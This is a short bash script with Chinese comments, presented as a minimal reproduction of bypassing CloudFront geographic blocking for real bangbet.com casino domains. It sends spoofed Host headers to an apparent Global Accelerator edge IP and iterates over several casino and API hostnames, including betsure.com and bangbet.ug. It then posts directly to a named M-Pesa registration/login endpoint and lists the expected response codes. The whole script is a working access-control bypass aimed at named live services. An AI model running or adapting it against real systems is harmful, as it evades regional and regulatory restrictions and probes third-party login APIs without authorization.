#!/usr/bin/env bash
# GA Host 复用绕过 CloudFront 地域封锁 —— 最小复现
GA_IP=${1:-75.2.6.166}
# 0) 被封锁的 CDN 侧基线（若出口被封应为 403）
curl -k --noproxy '*' -o /dev/null -w 'cloudfront: %{http_code}/%{size_download}\n' https://casino.bangbet.com/
# 1) 同一出口走 GA 边缘 + Host 头
curl -k --noproxy '*' -H 'Host: casino.bangbet.com' -o s.html -w 'ga_spa: %{http_code}/%{size_download}\n' "https://${GA_IP}/"
# 2) Host 复用矩阵
for h in casino.bangbet.com game.bangbet.com casino-api.bangbet.com casino-apic.bangbet.com casino-api.bangbet.ug casino-api.betsure.com minigame-apic.bangbet.com; do
  curl -k --noproxy '*' -o /dev/null -w "$h -> %{http_code}/%{size_download}\n" -H "Host: $h" "https://${GA_IP}/"
done
# 3) 直达业务 API（同一后端）
curl -k --noproxy '*' -X POST -H 'Host: casino-api.bangbet.com' -H 'Content-Type: application/json' -d '{}' \
  "https://${GA_IP}/api/center/mini/mpesa/regOrLogin"; echo
# 预期：cloudfront 403/986；ga_spa 200/6951；casino-api 404/107；minigame 4833；API {"result":104}